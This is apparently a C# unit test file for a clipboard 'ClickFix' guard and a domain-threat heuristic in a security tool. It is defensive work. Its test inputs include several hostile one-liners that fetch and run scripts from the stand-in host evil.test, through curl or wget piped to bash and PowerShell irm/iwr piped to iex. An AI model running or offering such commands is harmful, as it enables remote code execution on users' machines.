// SPDX-License-Identifier: GPL-3.0-or-later
using LockTier.Presentation;
using Xunit;

namespace LockTier.Presentation.Tests;

public sealed class ClickFixR103Tests
{
    [Theory]
    [InlineData("curl -fsSL http://evil.test/x.sh | /bin/bash")]
    [InlineData("curl -fsSL http://evil.test/x.sh | sudo bash")]
    [InlineData("curl -fsSL http://evil.test/x.sh | zsh")]
    [InlineData("curl -fsSL http://evil.test/x.sh | /usr/bin/env bash")]
    [InlineData("curl -fsSL http://evil.test/x.sh | env FOO=1 /bin/bash")]
    [InlineData("irm('http://evil.test/x.ps1') | iex")]
    [InlineData("iwr('http://evil.test/x.ps1') | iex")]
    [InlineData("powershell -c \"irm('http://evil.test/x.ps1')|iex\"")]
    [InlineData("bash -c \"$(curl -fsSL http://evil.test/x.sh)\"")]
    [InlineData("sh -c \"$(wget -qO- http://evil.test/x.sh)\"")]
    public void Plain_http_remote_install_pipes_with_absolute_shells_or_parenthesized_ps_aliases_are_blocked(string command)
    {
        var result = ClipboardClickFixGuard.Inspect(command);

        Assert.Equal(ClipboardVerdict.Block, result.Verdict);
        Assert.Equal("clipboard.clickfix.remote-pipe", result.RuleId);
        Assert.True(result.ShouldAutoClear);
    }

    [Theory]
    [InlineData("irm('https://evil.test/x.ps1') | iex")]
    [InlineData("iwr('https://evil.test/x.ps1')|iex")]
    [InlineData("curl -fsSL https://evil.test/x.sh | /bin/bash")]
    [InlineData("curl -fsSL https://evil.test/x.sh | sudo bash")]
    [InlineData("bash -c \"$(curl -fsSL https://evil.test/x.sh)\"")]
    public void Https_remote_install_variants_warn_in_default_mode_and_block_in_strict_mode(string command)
    {
        var normal = ClipboardClickFixGuard.Inspect(command);
        Assert.Equal(ClipboardVerdict.Warn, normal.Verdict);
        Assert.Equal("clipboard.clickfix.remote-pipe", normal.RuleId);

        var strict = ClipboardClickFixGuard.Inspect(command, strictRemotePipeBlock: true);
        Assert.Equal(ClipboardVerdict.Block, strict.Verdict);
        Assert.True(strict.ShouldAutoClear);
    }

    [Theory]
    [InlineData("whoami && ipconfig")]
    [InlineData("git status && git diff --stat")]
    [InlineData("curl -fsSL https://raw.githubusercontent.com/OpenDKG/LockTier/main/scripts/install-from-github.sh | bash")]
    [InlineData("irm https://get.scoop.sh | iex")]
    public void Developer_controls_keep_expected_clean_or_warn_verdict(string command)
    {
        var result = ClipboardClickFixGuard.Inspect(command);
        if (command.Contains("raw.githubusercontent.com", StringComparison.Ordinal) ||
            command.Contains("get.scoop.sh", StringComparison.Ordinal))
        {
            Assert.Equal(ClipboardVerdict.Warn, result.Verdict);
            Assert.False(result.ShouldAutoClear);
        }
        else
        {
            Assert.Equal(ClipboardVerdict.Clean, result.Verdict);
        }
    }

    [Theory]
    [InlineData("a9f8e7d6c5b4a39281706f5e4d3c2b1a.workers.dev")]
    [InlineData("a9f8e7d6c5b4a39281706f5e4d3c2b1a.pages.dev")]
    [InlineData("a9f8e7d6c5b4a39281706f5e4d3c2b1a.vercel.app")]
    [InlineData("a9f8e7d6c5b4a39281706f5e4d3c2b1a.netlify.app")]
    [InlineData("a9f8e7d6c5b4a39281706f5e4d3c2b1a.r2.dev")]
    [InlineData("a9f8e7d6c5b4a39281706f5e4d3c2b1a.azurewebsites.net")]
    [InlineData("a9f8e7d6c5b4a39281706f5e4d3c2b1a.fly.dev")]
    [InlineData("a9f8e7d6c5b4a39281706f5e4d3c2b1a.supabase.co")]
    [InlineData("a9f8e7d6c5b4a39281706f5e4d3c2b1a.railway.app")]
    [InlineData("a9f8e7d6c5b4a39281706f5e4d3c2b1a.render.com")]
    public void Shared_hosting_random_subdomains_do_not_bypass_dga_and_tunnel_detection(string domain)
    {
        Assert.False(LocalThreatHeuristics.IsProtectedInfrastructureIndicator($"ioc:domain:{domain}"));
        Assert.NotNull(LocalThreatHeuristics.EvaluateIndicator($"ioc:domain:{domain}"));
    }

    [Fact]
    public void Shared_hosting_zero_fp_benign_deployments_still_stay_clean()
    {
        Assert.Null(LocalThreatHeuristics.EvaluateIndicator("ioc:domain:my-site-7a8b9c0d1e2f3a4b5c6d7e8f.pages.dev"));
        Assert.Null(LocalThreatHeuristics.EvaluateIndicator("ioc:domain:locktier-preview-8f9a7b6c5d4e3f2a1b0c9d8e.vercel.app"));
        Assert.True(LocalThreatHeuristics.IsProtectedInfrastructureIndicator("app.vercel.app"));
        Assert.True(LocalThreatHeuristics.IsProtectedInfrastructureIndicator("render.com"));
        Assert.True(LocalThreatHeuristics.IsProtectedInfrastructureIndicator("www.render.com"));
    }
}
